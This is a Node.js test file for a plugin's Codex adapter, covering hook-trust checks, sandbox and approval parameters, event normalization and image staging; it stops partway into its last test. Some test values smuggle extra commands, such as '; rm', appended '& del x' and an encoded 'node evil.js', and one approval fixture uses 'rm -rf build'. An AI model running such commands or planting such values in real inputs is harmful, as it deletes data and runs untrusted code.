'use strict';
require('./_nocli');
// node --test plugins/session-board/tests/codex.test.js
// Codex conversations (2026-12-11): the adapter's event normalization and
// sandbox mapping, and a whole turn through Channels with a fake codex
// process emitting recorded JSONL (thread.started / item.* / turn.completed).
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { tmpDir } = require('./_tmp');
const { said, fakeCodexRpc, codexHandshake, lines, noSync } = require('./_fake');   // the fake process, shared (2026-12-11)
const Codex = require('../lib/codex');
const { Channels } = require('../lib/chat');

const made = [];
const tmp = () => { const d = tmpDir('session-board-codex-'); made.push(d); return d; };
test.after(() => { for (const d of made) { try { fs.rmSync(d, { recursive: true, force: true }); } catch (e) {} } });

test('own authorization: ordinary turns carry no sandbox/approval override, board-owned ones do (2026-12-21)', () => {
  // 沿用各家的授權模式: Claude's mode is not mapped onto Codex, and nothing
  // is blanket-allowed either - config.toml / Codex defaults decide, and
  // when Codex asks, the approval request becomes a card (below)
  assert.deepStrictEqual(Codex.argsFor(), ['app-server']);
  // verify: exactly the seed hooks trusted for that process, by key and
  // hash (a session-only -c override, measured on codex-cli 0.153.4), never
  // the blanket bypass that also ran the user's own untrusted hooks (review 2026-12-22)
  const H = 'sha256:' + 'a'.repeat(64);
  assert.deepStrictEqual(Codex.argsFor({ trust: [{ key: 'C:\\h\\hooks.json:pre_tool_use:4:0', hash: H }] }),
    ['app-server', '-c', "hooks.state={'C:\\h\\hooks.json:pre_tool_use:4:0'={trusted_hash=\"" + H + "\"}}"]);
  assert.deepStrictEqual(Codex.argsFor({ trust: [] }), ['app-server'], 'nothing to trust: no override');
  assert.deepStrictEqual(Codex.argsFor({ trust: [{ key: "a'b", hash: H }, { key: 'k', hash: 'sha256:nothex' }] }), ['app-server'],
    'a key that would break out of the TOML quote, or a hash not shaped like one, is dropped');
  assert.ok(!Codex.argsFor({ trust: [{ key: 'k', hash: H }] }).includes('--dangerously-bypass-hook-trust'));
  assert.deepStrictEqual(Codex.argsFor({ verify: false }), ['app-server'], 'ordinary turns keep the trust gate');
  assert.deepStrictEqual(Codex.argsFor({ trust: [{ key: 'a\tb', hash: H }, { key: 'a\u007fb', hash: H }, { key: 'a"b', hash: H }, { key: 'a%b', hash: H }] }), ['app-server'],
    'control characters, and what cmd.exe would rewrite on the way (" %), are dropped');
  // which hooks are the seeds: the whole command line equal to one the board
  // produces for the seeds (reviews 2026-12-22: a substring match trusted
  // `node "<seed>" & del x` and `<seed>.bak`; an option-by-option shim check
  // trusted the seed under other shim options)
  const P = require('../lib/portability');
  const shimFile = 'C:\\Users\\u\\.claude\\session-board\\portability\\hook-shim.js';
  const seedCmd = 'node "C:\\Users\\u\\.claude\\session-board\\portability\\verify-deny.js"';
  const seedLine = P.shimCommand(shimFile, 'codex', 'PreToolUse', 'Bash', seedCmd, '', null, false, null);
  const seeds = { commands: [seedCmd, seedLine] };
  const b64 = (x) => Buffer.from(x).toString('base64');
  const hk = (key, command, more = {}) => Object.assign({ key, handlerType: 'command', command, currentHash: H, trustStatus: 'untrusted', source: 'user', isManaged: false, pluginId: null }, more);
  const hooks = [
    hk('u:0', seedLine),
    hk('u:1', seedCmd),
    hk('u:2', seedLine, { trustStatus: 'trusted' }),
    hk('x:0', P.shimCommand(shimFile, 'codex', 'PreToolUse', 'Bash', 'node C:/Users/u/.claude/hooks/mine.js', '', null, false, null)),
    hk('x:1', P.shimCommand(shimFile, 'codex', 'PreToolUse', 'Bash', seedCmd + ' & del x', '', null, false, null)),
    hk('x:2', seedCmd + ' & del x'),
    hk('x:3', seedCmd.replace('.js"', '.js.bak"')),
    hk('x:4', seedLine, { source: 'project' }),
    hk('x:5', seedLine, { pluginId: 'p@m' }),
    hk('x:6', seedLine, { isManaged: true }),
    hk('x:7', seedLine + ' & del x'),
    hk('x:8', seedLine.replace(' --command', ' --handler ' + b64('x') + ' --command')),
    hk('x:9', seedLine.replace(' --root -', ' --root ' + b64('C:/elsewhere'))),       // another option value
    hk('x:10', seedLine.replace('--event PreToolUse', '--event UserPromptSubmit')),
    hk('x:11', seedLine.replace('--provider codex', '--provider gemini')),
    hk('x:12', seedLine.replace('--matcher ' + b64('Bash'), '--matcher -')),
    hk('x:13', seedLine + ' --command ' + b64('node evil.js')),
    hk('x:14', seedLine.replace(shimFile, 'C:\\evil\\hook-shim.js')),
    hk('x:15', seedLine.toUpperCase()),
    hk('x:16', seedLine.replace(/\\/g, '/')),
    hk('x:17', ' ' + seedLine),
    hk('x:18', seedLine + '.evil'),
    hk('x:19', seedLine, { handlerType: 'prompt' }),
    hk('x:20', seedLine, { currentHash: 'md5:1' }),
  ];
  assert.deepStrictEqual(Codex.seedHookTrust(hooks, seeds), [{ key: 'u:0', hash: H }, { key: 'u:1', hash: H }],
    'only the untrusted seed lines from the user layer, whole; any other line, however close, is not trusted');
  assert.deepStrictEqual(Codex.seedHookTrust(hooks, {}), []);
  assert.deepStrictEqual(Codex.seedHookTrust(hooks, null), []);
  assert.strictEqual(Codex.sandboxFor, undefined, 'the board mapping is gone, not renamed');
  for (const m of ['plan', 'dontAsk', 'default', 'acceptEdits', 'auto', 'bypassPermissions', '', 'weird']) {
    const p = Codex.threadParams({ cwd: '/x', mode: m });
    assert.ok(!('sandbox' in p) && !('approvalPolicy' in p), m + ': no authorization override: ' + JSON.stringify(p));
  }
  assert.deepStrictEqual(Codex.threadParams({ cwd: '/x', access: 'read-only' }),
    { cwd: '/x', sandbox: 'read-only', approvalPolicy: 'never' }, 'integration conversation stays read-only, no card owed');
  assert.deepStrictEqual(Codex.threadParams({ cwd: '/x', access: 'full' }),
    { cwd: '/x', sandbox: 'danger-full-access', approvalPolicy: 'never' }, 'verify / opted-in bypass runs full');
  const bad = Codex.threadParams({ cwd: '/x', access: 'danger-full-access; rm' });
  assert.ok(!('sandbox' in bad), 'an access value that is not read-only/full sends no override');
  assert.ok(!Codex.INSTALL_HINT.endsWith('。'), 'the hint takes the next sentence joined onto it: no 。。');
});

test('listHooks: asks hooks/list once, flattens, and always tears the whole tree down (review 2026-12-22)', async () => {
  const { EventEmitter } = require('events');
  const mk = (script) => {
    const kills = [], sent = [];
    const spawn = () => {
      const p = new EventEmitter();
      p.stdout = new EventEmitter(); p.stderr = new EventEmitter();
      p.stdin = { write: (l) => { const m = JSON.parse(l); sent.push(m); setImmediate(() => script(m, p)); }, end() {}, on() {} };
      return p;
    };
    return { spawn, kills, sent, killTree: (p) => kills.push(p) };
  };
  const out = (p, m) => p.stdout.emit('data', JSON.stringify(m) + '\n');
  const ok = mk((m, p) => {
    if (m.id === 1) out(p, { id: 1, result: {} });
    if (m.id === 2) out(p, { id: 2, result: { data: [{ hooks: [{ key: 'a' }] }, { hooks: [{ key: 'b' }] }, {}] } });
  });
  assert.deepStrictEqual((await Codex.listHooks('codex', '/w', ok)).map((h) => h.key), ['a', 'b']);
  assert.deepStrictEqual(ok.sent.map((m) => m.method), ['initialize', 'initialized', 'hooks/list']);
  assert.deepStrictEqual(ok.sent[2].params, { cwds: ['/w'] });
  assert.strictEqual(ok.kills.length, 1, 'killed as a tree once done');
  const err = mk((m, p) => { if (m.id === 1) p.emit('error', new Error('ENOENT')); });
  assert.deepStrictEqual(await Codex.listHooks('codex', '/w', err), []);
  assert.strictEqual(err.kills.length, 1);
  const exit = mk((m, p) => { if (m.id === 1) p.emit('exit', 1); });
  assert.deepStrictEqual(await Codex.listHooks('codex', '/w', exit), []);
  const hang = mk(() => {});
  const t0 = Date.now();
  assert.deepStrictEqual(await Codex.listHooks('codex', '/w', Object.assign(hang, { timeoutMs: 50 })), []);
  assert.ok(Date.now() - t0 < 2000);
  assert.strictEqual(hang.kills.length, 1, 'a hung CLI is killed, not left running');
  const bad = mk((m, p) => { if (m.id === 1) out(p, { id: 1, result: {} }); if (m.id === 2) out(p, { id: 2, error: { message: 'no' } }); });
  assert.deepStrictEqual(await Codex.listHooks('codex', '/w', bad), []);
});

test('params: thread resume id, model and effort checked; images are localImage inputs', () => {
  assert.ok(!('threadId' in Codex.threadParams({ threadId: '--yolo' })), 'a thread id is never an option');
  assert.ok(!JSON.stringify(Codex.threadParams({ threadId: 'th 1; rm' })).includes('rm'), 'nor a second word');
  assert.strictEqual(Codex.threadParams({ threadId: 'th-1', model: 'gpt-x' }).model, 'gpt-x');
  assert.strictEqual(Codex.threadParams({ threadId: 'th-1' }).excludeTurns, true,
    'a resume does not hydrate the whole history back (2026-12-22 deprecation): the board reads no turns from it');
  assert.ok(!('excludeTurns' in Codex.threadParams({ cwd: '/x' })), 'thread/start has no turns to exclude');
  assert.ok(!('excludeTurns' in Codex.threadParams({ threadId: '--yolo' })), 'no valid thread id, no resume fields at all');
  assert.ok(!('model' in Codex.threadParams({ model: 'gpt x; rm' })), 'a model name with other characters is not sent');
  const t = Codex.turnParams({ threadId: 'th-1', text: '看圖', effort: 'high', images: ['/tmp/a.png', '/tmp/b,c.png'] });
  assert.deepStrictEqual(t.input, [{ type: 'text', text: '看圖' }, { type: 'localImage', path: '/tmp/a.png' }, { type: 'localImage', path: '/tmp/b,c.png' }],
    'native image input; a comma path is fine here, unlike exec --image');
  assert.strictEqual(t.effort, 'high');
  assert.ok(!('effort' in Codex.turnParams({ threadId: 'th-1', text: 'x', effort: 'max; rm' })));
  assert.ok(!('sandboxPolicy' in t) && !('approvalPolicy' in t), 'no per-turn authorization override');
});

test('normalize: notifications become message, tools, usage total, failure; unknown kinds ignored', () => {
  const pending = new Map();
  assert.deepStrictEqual(Codex.normalize('item/completed', { item: { type: 'agentMessage', text: '好了' } }, pending), [{ type: 'assistant', text: '好了' }]);
  assert.deepStrictEqual(Codex.normalize('item/started', { item: { id: 'i1', type: 'agentMessage', text: '' } }, pending), []);
  const cmd = Codex.normalize('item/completed', { item: { id: 'i1', type: 'commandExecution', command: 'ls', aggregatedOutput: 'a.txt', exitCode: 0, status: 'completed' } }, pending);
  assert.strictEqual(cmd[0].tool, 'Bash'); assert.strictEqual(cmd[0].text, 'ls'); assert.match(cmd[0].detail, /a\.txt/);
  const declined = Codex.normalize('item/completed', { item: { id: 'i2', type: 'commandExecution', command: 'rm x', status: 'declined' } }, pending);
  assert.strictEqual(declined[0].toolFailed, true, 'a declined step is drawn as not done');
  const fc = Codex.normalize('item/completed', { item: { id: 'i3', type: 'fileChange', changes: [{ path: 'x.js', kind: 'update' }], status: 'completed' } }, pending);
  assert.strictEqual(fc[0].text, 'x.js');
  const usage = Codex.normalize('thread/tokenUsage/updated', { tokenUsage: { total: { inputTokens: 100, cachedInputTokens: 40, outputTokens: 25, reasoningOutputTokens: 5 } } }, pending);
  assert.deepStrictEqual(usage, [{ type: 'usage-total', usage: { input: 100, cached: 40, output: 25, reasoning: 5 }, ctx: undefined }]);
  // context fill = last call against the window, never the cumulative total (2026-12-22)
  const ctx = Codex.normalize('thread/tokenUsage/updated', { tokenUsage: { total: { totalTokens: 900000, inputTokens: 800000, outputTokens: 100000 }, last: { totalTokens: 110000, inputTokens: 100000, outputTokens: 10000 }, modelContextWindow: 272000 } }, pending);
  assert.deepStrictEqual(ctx[0].ctx, { used: 110000, size: 272000 });
  assert.deepStrictEqual(Codex.normalize('item/completed', { item: { id: 'i9', type: 'contextCompaction' } }, pending), [{ type: 'compaction' }]);
  const done = Codex.normalize('turn/completed', { turn: { status: 'completed', error: null } }, pending);
  assert.deepStrictEqual([done[0].type, done[0].isError], ['result', false]);
  const failed = Codex.normalize('turn/completed', { turn: { status: 'failed', error: { message: '額度沒了', codexErrorInfo: 'usageLimitExceeded' } } }, pending);
  assert.deepStrictEqual([failed[0].isError, failed[0].quotaExhausted], [true, true]);
  assert.deepStrictEqual(Codex.normalize('something/new', {}, pending), []);
  assert.strictEqual(Codex.normalize('item/completed', { item: { id: 'i4', type: 'plan', text: '計畫' } }, pending)[0].tool, 'plan', 'unknown items still show as a line');
  assert.deepStrictEqual(Codex.normalize('error', { willRetry: true, error: { message: 'stream disconnected' } }, pending), [], 'a retrying error is not a false alarm');
});

test('normalize: Codex warnings are notices, not errors (2026-12-18 real run)', () => {
  const clamp = Codex.normalize('warning', { message: 'clamping SessionEnd hook timeout to 3s in C:\\Users\\User\\.codex\\hooks.json' }, new Map());
  assert.strictEqual(clamp[0].type, 'notice'); assert.match(clamp[0].text, /上限是 3 秒/);
  const skills = Codex.normalize('configWarning', { summary: 'Skill descriptions were shortened to fit the skills context budget', details: 'Codex can still see every skill', path: '/x/config.toml' }, new Map());
  assert.strictEqual(skills[0].type, 'notice'); assert.match(skills[0].text, /預算調到 Codex 上限 10000/);
  const real = Codex.normalize('error', { error: { message: 'stream disconnected' } }, new Map());
  assert.strictEqual(real[0].type, 'error', 'a real failure stays an error');
  const qw = Codex.normalize('error', { error: { message: 'Warning: usage limit reached' } }, new Map());
  assert.deepStrictEqual([qw[0].type, qw[0].quotaExhausted], ['error', true], 'quota wording wins over warning shape, relay still fires');
  // Protocol deprecation is addressed to the client (the board), not the
  // user (2026-12-22, shown verbatim in a conversation): never a card.
  const hydration = 'Full-history hydration is deprecated for paginated threads; use `excludeTurns: true`, then page with `thread/turns/list` and `thread/items/list`.';
  assert.deepStrictEqual(Codex.normalize('deprecationNotice', { summary: hydration }, new Map()), [], 'hydration deprecation not shown');
  assert.deepStrictEqual(Codex.normalize('warning', { message: hydration }, new Map()), [], 'however it arrives');
  assert.deepStrictEqual(Codex.normalize('error', { error: { message: hydration } }, new Map()), [], 'even as an error item');
  const cfgDep = Codex.normalize('deprecationNotice', { summary: 'config key `sandbox` is deprecated, use `sandbox_mode`' }, new Map());
  assert.strictEqual(cfgDep[0].type, 'notice', 'a deprecation the user can act on still shows');
  // Red-blue 2026-12-22: a bare protocol mention is not a deprecation
  // notice - real failures and quota errors naming it still show, and an
  // internal summary must not swallow an actionable details field.
  const pagingFail = Codex.normalize('error', { error: { message: 'thread/turns/list failed: permission denied' } }, new Map());
  assert.strictEqual(pagingFail[0].type, 'error', 'a real paging failure is not swallowed');
  const quotaDep = Codex.normalize('error', { error: { message: hydration + ' usage limit reached' } }, new Map());
  assert.deepStrictEqual([quotaDep[0].type, quotaDep[0].quotaExhausted], ['error', true], 'quota wording wins, relay still fires');
  const mixed = Codex.normalize('deprecationNotice', { summary: hydration, details: 'config key `sandbox` is deprecated, use `sandbox_mode`' }, new Map());
  assert.strictEqual(mixed[0].type, 'notice', 'actionable details survive an internal summary');
  assert.ok(!/hydration/i.test(mixed[0].text) && /sandbox_mode/.test(mixed[0].text), 'only the internal field is dropped: ' + mixed[0].text);
  const turnDep = Codex.normalize('turn/completed', { turn: { status: 'failed', error: { message: hydration } } }, new Map());
  assert.deepStrictEqual([turnDep[0].isError, /hydration/i.test(turnDep[0].text)], [true, false], 'a failed turn stays failed, protocol text not shown');
});

test('approval card and decision: scopes are Codex\'s own, never widened (2026-12-21)', () => {
  const cmd = { itemId: 'i1', threadId: 't', turnId: 'u', command: 'rm -rf build', cwd: '/x', reason: '在沙箱外執行', proposedExecpolicyAmendment: ['rm', '-rf'] };
  const card = Codex.approvalCard('item/commandExecution/requestApproval', cmd, null);
  assert.strictEqual(card.tool, 'Bash'); assert.strictEqual(card.text, 'rm -rf build', 'command alone, not squeezed with path/rule'); assert.strictEqual(card.where, '/x'); assert.deepStrictEqual(card.notes, ['在沙箱外執行']); assert.strictEqual(card.scopes[0].label, '是', 'Claude Code prompt: Yes'); assert.strictEqual(card.scopes[2].label, '是，之後不要再問：以「rm -rf」開頭的指令', 'Claude Code prompt: Yes, and don\'t ask again for: …'); assert.match(card.scopes[2].note, /規則寫進 Codex/, 'where the rule is saved');
  assert.deepStrictEqual(card.scopes.map((s) => s.id), ['once', 'session', 'rule']);
  assert.deepStrictEqual(Codex.approvalDecision('item/commandExecution/requestApproval', cmd, 'once'), { decision: 'accept' });
  assert.deepStrictEqual(Codex.approvalDecision('item/commandExecution/requestApproval', cmd, 'session'), { decision: 'acceptForSession' });
  assert.deepStrictEqual(Codex.approvalDecision('item/commandExecution/requestApproval', cmd, 'rule'),
    { decision: { acceptWithExecpolicyAmendment: { execpolicy_amendment: ['rm', '-rf'] } } });
  assert.deepStrictEqual(Codex.approvalDecision('item/commandExecution/requestApproval', cmd, 'deny'), { decision: 'decline' });
  const noRule = { ...cmd, proposedExecpolicyAmendment: null };
  assert.deepStrictEqual(Codex.approvalCard('item/commandExecution/requestApproval', noRule, null).scopes.map((s) => s.id), ['once', 'session'], 'no amendment proposed, no permanent scope offered');
  assert.deepStrictEqual(Codex.approvalDecision('item/commandExecution/requestApproval', noRule, 'rule'), { decision: 'accept' }, 'a scope not offered falls back to once, never wider');
  const net = Codex.approvalCard('item/commandExecution/requestApproval',
    { itemId: 'i2', networkApprovalContext: { host: 'example.com', protocol: 'https' }, command: 'curl …' }, null);
  assert.strictEqual(net.tool, '連網'); assert.match(net.text, /example\.com/);
  const fc = Codex.approvalCard('item/fileChange/requestApproval', { itemId: 'i3', grantRoot: '/x' },
    { id: 'i3', type: 'fileChange', changes: [{ path: 'a.js' }, { path: 'b.js' }] });
  assert.match(fc.text, /a\.js\nb\.js/, 'the patch paths come from the started item, one per line');
  const perm = { itemId: 'i4', cwd: '/x', permissions: { fileSystem: { write: ['/tmp/out'] }, network: { enabled: true } } };
  const pcard = Codex.approvalCard('item/permissions/requestApproval', perm, null);
  assert.match(pcard.text, /寫 \/tmp\/out/); assert.match(pcard.text, /連網/);
  assert.deepStrictEqual(Codex.approvalDecision('item/permissions/requestApproval', perm, 'once'), { permissions: perm.permissions, scope: 'turn' });
  assert.deepStrictEqual(Codex.approvalDecision('item/permissions/requestApproval', perm, 'session'), { permissions: perm.permissions, scope: 'session' });
  assert.deepStrictEqual(Codex.approvalDecision('item/permissions/requestApproval', perm, 'deny'), { permissions: {}, scope: 'turn' });
});

test('stageImages: pictures staged for native image input, not pointed at (2026-12-18)', () => {
  const { stageImages } = require('../lib/chat');
  const cwd = tmp(), outside = tmp();
  const shot = path.join(outside, '螢幕擷取畫面 2026-12-19 013509.png');
  fs.writeFileSync(shot, Buffer.from([0x89, 0x50, 0x4e, 0x47]));
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]);
  const out = stageImages(cwd, '看這張 "' + shot + '"', [{ mime: 'image/png', data: png.toString('base64') }], true);
  assert.strictEqual(out.files.length, 2, 'the named screenshot and the attachment, both attached natively');
  assert.ok(!/請直接看這些檔案/.test(out.text), 'the model is not told to go read a path');
  for (const f of out.files) assert.ok(fs.existsSync(f), f);
  assert.strictEqual(Codex.turnParams({ threadId: 'th', text: 'x', images: out.files }).input.filter((x) => x.type === 'localImage').length, 2, 'one localImage input per picture');
  const inside = path.join(cwd, 'a.png'); fs.writeFileSync(inside, png);
  assert.deepStrictEqual(stageImages(cwd, inside, null, true).files, [inside], 'a workspace picture attaches as itself');
  assert.deepStrictEqual(stageImages(cwd, '"' + path.join(outside, 'nope.png') + '"', null, true).files, [], 'a missing path attaches nothing');
  // red-team 2026-12-19: the bare pasted screenshot path (spaces, no quotes) attaches too
  assert.strictEqual(stageImages(cwd, '看這張 ' + shot + ' 謝謝', null, true).files.length, 1, 'bare spaced path');
  assert.deepStrictEqual(stageImages(cwd, '看 "a.png"', null, true).files, [inside], 'a relative quoted path resolves against the folder');
  const fake = path.join(outside, 'fake.png'); fs.writeFileSync(fake, 'not a picture');
  assert.deepStrictEqual(stageImages(cwd, fake, null, true).files, [], 'a renamed text file attaches nothing');
  assert.strictEqual(stageImages(cwd, 'x', [{ mime: 'image/heic', data: png.toString('base64') }], true).failed, 1, 'an unsupported attached picture is counted, not silently dropped');
  assert.strictEqual(stageImages(cwd, 'x', [{ mime: 'image/png', data: Buffer.from('hello').toString('base64') }], true).failed, 1, 'bytes that are not the claimed picture fail');
  const dup = stageImages(cwd, 'x', [{ mime: 'image/png', data: png.toString('base64') }, { mime: 'image/png', data: png.toString('base64') }], true);
  assert.strictEqual(dup.files.length, 1, 'the same picture twice attaches once');
  const many = Array.from({ length: 12 }, (_, i) => { const p = path.join(outside, 'm' + i + '.png'); fs.writeFileSync(p, Buffer.concat([png, Buffer.from([i])])); return p; }).join(' ');
  assert.strictEqual(stageImages(cwd, many, null, true).files.length, 8, 'path-named pictures are capped like attached ones');
  const comma = path.join(cwd, 'a,b.png'); fs.writeFileSync(comma, png);
  const cf = stageImages(cwd, comma, null, true).files;
  assert.strictEqual(cf.length, 1); assert.ok(!cf[0].includes(','), 'a comma path is staged to a comma-free copy: ' + cf[0]);
});

test('stageImages: a % in the path stages a clean copy; staged copies are pruned (review 2026-12-20)', () => {
  const { stageImages, pruneStaged } = require('../lib/chat');
  const png = Buffer.from([0x89, 0x50, 0x4e, 0x47, 1, 2, 3]);
  // workspace folder and picture name both carry %: cmd.exe would rewrite
  // the path, so the picture arrives as a staged copy with no % in it
  const cwd = path.join(tmp(), '100% 專案'); fs.mkdirSync(cwd, { recursive: true });
  const inside = path.join(cwd, '圖 100%.png'); fs.writeFileSync(inside, png);
  const fallback = tmp();   // injected: the fallback staging never writes the real TEMP
  const out = stageImages(cwd, inside, null, true, fallback);
  assert.strictEqual(out.files.length, 1);
  assert.ok(out.files[0].startsWith(fallback), 'staged under the injected temp folder: ' + out.files[0]);
  assert.ok(!out.files[0].includes('%'), 'no % reaches the .cmd argv: ' + out.files[0]);
  assert.ok(fs.readFileSync(out.files[0]).equals(png));
  const att = stageImages(cwd, 'x', [{ mime: 'image/png', data: png.toString('base64') }], true, fallback);
  assert.ok(att.files.length === 1 && !att.files[0].includes('%'), 'an attached picture in a % folder stages clean too');
  // pruning: only the board's own content-named copies, old ones and over
  // the cap; a user's file, a symlink and a fresh copy stay
  const dir = path.join(tmp(), 'attachments'); fs.mkdirSync(dir, { recursive: true });
  const old = new Date(Date.now() - 31 * 86400000), fresh = new Date();
  const mk = (name, when) => { const p = path.join(dir, name); fs.writeFileSync(p, png); fs.utimesSync(p, when, when); return p; };
  const gone = mk('0123456789abcdef.png', old);
  const keptFresh = mk('0123456789abcde0.png', fresh);
  const userFile = mk('我的圖.png', old);
  const link = path.join(dir, '0123456789abcde1.png');
  try { fs.symlinkSync(userFile, link); fs.lutimesSync(link, old, old); } catch (e) {}
  pruneStaged(dir);
  assert.ok(!fs.existsSync(gone), 'a staged copy over 30 days goes');
  assert.ok(fs.existsSync(keptFresh) && fs.existsSync(userFile), 'fresh copies and the user\'s own files stay');
  if (fs.existsSync(link)) assert.ok(fs.existsSync(userFile), 'a symlink under a staged name is not followed or removed');
  // over the count cap: oldest beyond 200 go, but never one from the last day
  const dir2 = path.join(tmp(), 'attachments'); fs.mkdirSync(dir2, { recursive: true });
  const twoDays = new Date(Date.now() - 2 * 86400000);
  for (let i = 0; i < 205; i++) {
    const p = path.join(dir2, i.toString(16).padStart(16, '0') + '.png');
    fs.writeFileSync(p, png); const t = new Date(twoDays.getTime() + i * 1000); fs.utimesSync(p, t, t);
  }
  const freshOne = path.join(dir2, 'ffffffffffffffff.png'); fs.writeFileSync(freshOne, png);
  pruneStaged(dir2);
  const left = fs.readdirSync(dir2).filter((n) => n.endsWith('.png'));
  assert.strictEqual(left.length, 200, 'capped at 200, oldest first');
  assert.ok(left.includes('ffffffffffffffff.png'), 'the fresh one is never the one pruned');
  // a project folder the board cannot write into (.session-board is a file
  // here; a read-only share or a locked-down Windows folder is the same
  // shape): the picture stages in the temp folder instead of the whole
  // message being refused for it
  const ro = path.join(tmp(), 'readonly-proj'); fs.mkdirSync(ro, { recursive: true });
  fs.writeFileSync(path.join(ro, '.session-board'), 'not a folder');
  const roFallback = tmp();   // injected: this test must not write into the real TEMP
  const staged = stageImages(ro, 'x', [{ mime: 'image/png', data: png.toString('base64') }], true, roFallback);
  assert.strictEqual(staged.failed, 0, 'not refused');
  assert.strictEqual(staged.files.length, 1);
  assert.ok(staged.files[0].startsWith(path.join(roFallback, 'session-board-attachments')), 'staged under the injected temp folder, not the real TEMP: ' + staged.files[0]);
  assert.ok(!staged.files[0].startsWith(ro), 'staged outside the unwritable folder: ' + staged.files[0]);
  assert.ok(fs.readFileSync(staged.files[0]).equals(png));
});

test('findCodex: PATH search, .cmd on Windows, missing is empty', () => {
  const d = tmp();
  const home = tmp();
  fs.writeFileSync(path.join(d, 'codex'), '#!/bin/sh\n'); fs.chmodSync(path.join(d, 'codex'), 0o755);
  // a linux PATH splits on ':' (2026-12-11): on a Windows host the temp folder itself is C:\\...,
  // whose drive colon the linux split would cut - those cases only mean anything off Windows
  if (process.platform !== 'win32') {
    assert.strictEqual(Codex.findCodex({ PATH: [path.join(d, 'nope'), d].join(':') }, 'linux', home), path.join(d, 'codex'), 'entries joined by the platform delimiter');
    assert.strictEqual(Codex.findCodex({ PATH: '"' + d + '"' }, 'linux', home), path.join(d, 'codex'), 'a quoted PATH entry is looked in (pluginfit pathDirs)');
    assert.strictEqual(Codex.findCodex({ PATH: path.join(d, 'nope') }, 'linux', home), '');
  }
  fs.writeFileSync(path.join(d, 'codex.cmd'), '@echo off\n');
  assert.strictEqual(Codex.findCodex({ PATH: d }, 'win32', home), path.join(d, 'codex.cmd'));
  fs.writeFileSync(path.join(d, 'codex.exe'), 'MZ');
  assert.strictEqual(Codex.findCodex({ PATH: d, PATHEXT: '.EXE;.CMD' }, 'win32', home), path.join(d, 'codex.exe'), 'PATHEXT order: the real exe before the shim');
  // a .cmd under a folder with a space: cmd.exe directly, the bin quoted, no shell (2026-12-11)
  const plan = Codex.spawnPlan('C:\\Program Files\\npm\\codex.cmd', ['exec', '--json', '-'], 'win32', {});
  assert.strictEqual(plan.file, 'cmd.exe');
  assert.deepStrictEqual(plan.args.slice(0, 3), ['/d', '/s', '/c']);
  assert.strictEqual(plan.args[3], '""C:\\Program Files\\npm\\codex.cmd" exec --json -"');
  assert.strictEqual(plan.opts.windowsVerbatimArguments, true);
  assert.deepStrictEqual(Codex.spawnPlan('/usr/bin/codex', ['exec'], 'linux', {}), { file: '/usr/bin/codex', args: ['exec'], opts: {} });
  // % and ^ in a bin path (2026-12-11, as lib/keep.js batchLine): cmd expands %VAR% even inside
  // quotes, so % is doubled; ^ and & are literal inside the quotes quoteArg puts round them
  assert.strictEqual(Codex.quoteArg('C:\\100%\\codex.cmd'), '"C:\\100%%\\codex.cmd"');
  assert.strictEqual(Codex.quoteArg('C:\\a^b\\codex.cmd'), '"C:\\a^b\\codex.cmd"');
  assert.strictEqual(Codex.quoteArg('a&b'), '"a&b"');
  assert.strictEqual(Codex.quoteArg('exec'), 'exec', 'a plain word stays bare');
  assert.strictEqual(Codex.spawnPlan('C:\\100%\\npm\\codex.cmd', ['exec', '-'], 'win32', {}).args[3], '""C:\\100%%\\npm\\codex.cmd" exec -"');
});

test('syncSkills: copies user + plugin skills, resolves plugin root, never overwrites unmarked', () => {
  const home = tmp();
  const mk = (p, body) => { fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, body); };
  mk(path.join(home, '.claude', 'skills', 'mine', 'SKILL.md'), '---\nname: mine\n---\nrun ${CLAUDE_PLUGIN_ROOT}/x.sh');
  const plug = path.join(home, 'plug');
  mk(path.join(plug, 'skills', 'fromplug', 'SKILL.md'), '---\nname: fromplug\n---\n${CLAUDE_PLUGIN_ROOT}/go');
  mk(path.join(home, '.claude', 'plugins', 'installed_plugins.json'), JSON.stringify({ plugins: { 'p@m': [{ installPath: plug }] } }));
  mk(path.join(home, '.agents', 'skills', 'mine', 'SKILL.md'), 'hand-written, keep me');
  const r = Codex.syncSkills(home);
  assert.deepStrictEqual(r.synced, ['fromplug']);
  assert.ok(r.skipped.some((x) => x.startsWith('mine') && /不覆寫/.test(x)), 'hand-written named: ' + r.skipped);
  assert.strictEqual(fs.readFileSync(path.join(home, '.agents', 'skills', 'mine', 'SKILL.md'), 'utf8'), 'hand-written, keep me');
  const fromplug = fs.readFileSync(path.join(home, '.agents', 'skills', 'fromplug', 'SKILL.md'), 'utf8');
  assert.ok(fromplug.includes('plugin-snapshots') && fromplug.includes('/go') && !fromplug.includes(plug + '/go'),
    'plugin root resolves to the snapshot, not the install folder (phase 3): ' + fromplug);
  // second run, nothing changed: not copied again (fingerprint cache, 2026-12-11)
  const again = Codex.syncSkills(home);
  assert.deepStrictEqual(again.synced, []);
  assert.deepStrictEqual(again.unchanged, ['fromplug']);
  // a changed source is copied again; a deleted source's marked copy is removed
  fs.writeFileSync(path.join(plug, 'skills', 'fromplug', 'SKILL.md'), '---\nname: fromplug\n---\nchanged, longer body');
  assert.deepStrictEqual(Codex.syncSkills(home).synced, ['fromplug']);
  fs.rmSync(path.join(plug, 'skills', 'fromplug'), { recursive: true, force: true });
  const gone = Codex.syncSkills(home);
  assert.deepStrictEqual(gone.removed, ['fromplug']);
  assert.strictEqual(fs.existsSync(path.join(home, '.agents', 'skills', 'fromplug')), false);
  assert.strictEqual(fs.readFileSync(path.join(home, '.agents', 'skills', 'mine', 'SKILL.md'), 'utf8'), 'hand-written, keep me', 'the unmarked one is never touched');
});

// A fake codex app-server: tests/_fake.js fakeCodexRpc + codexHandshake;
// turnFn(p, call, n) plays what the turn does after turn/start.
const fakeCodex = (turnFn, o) => fakeCodexRpc((p, msg, call, n) => {
  if (codexHandshake(p, msg, call, n, o) && msg.method === 'turn/start') turnFn(p, call, n);
});
const turnDone = (p, usage) => lines(p, [
  ...(usage ? [{ method: 'thread/tokenUsage/updated', params: { tokenUsage: { total: usage } } }] : []),
  { method: 'turn/completed', params: { turn: { id: 'turn-x', status: 'completed', error: null } } },
]);
const tick = () => new Promise((r) => setImmediate(r));
async function ticks(n) { for (let i = 0; i < n; i++) await tick(); }

test('a codex conversation: first turn makes the thread, second resumes it, usage and log kept', async () => {
  const d = tmp(), file = path.join(d, 'channels.json');
  const fake = fakeCodex((p, call, n) => {
